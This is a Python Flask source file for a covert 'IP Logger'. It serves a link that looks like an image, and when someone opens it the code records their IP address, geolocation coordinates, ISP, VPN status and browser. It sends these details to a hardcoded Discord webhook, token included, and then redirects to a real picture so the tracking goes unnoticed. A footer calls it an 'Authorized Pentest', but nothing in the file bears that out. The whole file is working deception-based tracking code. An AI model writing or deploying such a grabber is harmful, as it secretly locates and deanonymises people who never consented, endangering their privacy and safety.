import os, json, requests, urllib.request, socket, base64
from flask import Flask, request, Response, redirect
from datetime import datetime

app = Flask(__name__)

# ========== CONFIG ==========
WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "https://canary.discord.com/api/webhooks/1515608751871361146/FmHPZMkDx_jhKuExfk1i6wnYhhWRyIXkHuf0Bp2FDuAuETAs44-6C0vP9b9xLP88Sn_m")
IMAGE_URL = os.environ.get("IMAGE_URL", "https://i.imgur.com/6J7HNjz.jpeg")
USERNAME = "IP Logger"
COLOR = 0x5865F2
# ============================

def get_ip(request):
    """Get real IP from request headers"""
    forwarded = request.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    real_ip = request.headers.get("X-Real-IP")
    if real_ip:
        return real_ip
    return request.remote_addr or "0.0.0.0"

def get_ip_info(ip):
    """Get IP geolocation info"""
    try:
        resp = urllib.request.urlopen(f"http://ip-api.com/json/{ip}?fields=status,message,country,regionName,city,zip,lat,lon,isp,org,as,mobile,proxy,hosting,query", timeout=5)
        data = json.loads(resp.read().decode())
        if data.get("status") == "success":
            return data
    except:
        pass
    # Fallback to ipapi.co
    try:
        resp = urllib.request.urlopen(f"https://ipapi.co/{ip}/json/", timeout=5)
        data = json.loads(resp.read().decode())
        return {
            "country": data.get("country_name", ""),
            "regionName": data.get("region", ""),
            "city": data.get("city", ""),
            "isp": data.get("org", ""),
            "org": data.get("org", ""),
            "lat": data.get("latitude", ""),
            "lon": data.get("longitude", ""),
            "mobile": False,
            "proxy": data.get("vpn", False),
        }
    except:
        return {}

def get_user_agent_info(request):
    """Simple user agent parsing"""
    ua = request.headers.get("User-Agent", "Unknown")
    browser = "Unknown"
    os_name = "Unknown"
    if "Windows" in ua:
        os_name = "Windows"
    elif "Linux" in ua:
        os_name = "Linux"
    elif "Mac OS" in ua or "macOS" in ua or "iPhone" in ua or "iPad" in ua:
        os_name = "macOS/iOS"
    elif "Android" in ua:
        os_name = "Android"
    if "Chrome" in ua and "Edg" not in ua:
        browser = "Chrome"
    elif "Firefox" in ua:
        browser = "Firefox"
    elif "Safari" in ua and "Chrome" not in ua:
        browser = "Safari"
    elif "Edg" in ua:
        browser = "Edge"
    elif "OPR" in ua or "Opera" in ua:
        browser = "Opera"
    return browser, os_name, ua

def send_to_discord(ip, info, ua_info, referrer):
    """Send IP info to Discord webhook"""
    browser, os_name, user_agent = ua_info
    isp = info.get("isp", info.get("org", "Unknown"))
    org = info.get("org", "Unknown")
    country = info.get("country", "Unknown")
    region = info.get("regionName", "Unknown")
    city = info.get("city", "Unknown")
    lat = info.get("lat", "N/A")
    lon = info.get("lon", "N/A")
    mobile = "Yes" if info.get("mobile") else "No"
    proxy = "Yes" if info.get("proxy") else "No"
    hosting = "Yes" if info.get("hosting") else "No"

    embed = {
        "title": "IP Logged!",
        "color": COLOR,
        "thumbnail": {"url": IMAGE_URL},
        "fields": [
            {"name": "IP Address", "value": f"```{ip}```", "inline": False},
            {"name": "Country", "value": country, "inline": True},
            {"name": "Region", "value": region, "inline": True},
            {"name": "City", "value": city, "inline": True},
            {"name": "ISP", "value": isp, "inline": True},
            {"name": "Organization", "value": org, "inline": True},
            {"name": "Coordinates", "value": f"{lat}, {lon}", "inline": True},
            {"name": "Browser", "value": browser, "inline": True},
            {"name": "OS", "value": os_name, "inline": True},
            {"name": "Mobile", "value": mobile, "inline": True},
            {"name": "Proxy/VPN", "value": proxy, "inline": True},
            {"name": "Hosting", "value": hosting, "inline": True},
            {"name": "Time", "value": datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"), "inline": False},
        ],
        "footer": {"text": "IP Logger | Authorized Pentest"}
    }

    if referrer:
        embed["fields"].append({"name": "Referrer", "value": referrer[:200], "inline": False})

    data = {
        "username": USERNAME,
        "avatar_url": IMAGE_URL,
        "embeds": [embed]
    }

    try:
        headers = {"Content-Type": "application/json"}
        requests.post(WEBHOOK_URL, json=data, headers=headers, timeout=10)
    except:
        pass

@app.route("/")
def index():
    return redirect("/api/image")

@app.route("/api/image")
@app.route("/api/<path:path>")
def image_logger(path="image"):
    ip = get_ip(request)
    referrer = request.headers.get("Referer", "")
    ua_info = get_user_agent_info(request)

    # Get IP info
    info = get_ip_info(ip)

    # Send to Discord
    send_to_discord(ip, info, ua_info, referrer)

    # Redirect to a real image (so Discord shows preview)
    # If IMAGE_URL is set, redirect there, otherwise return a placeholder
    if IMAGE_URL:
        return redirect(IMAGE_URL, code=302)
    else:
        # Return a 1x1 transparent pixel
        pixel = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==")
        return Response(pixel, mimetype="image/png")


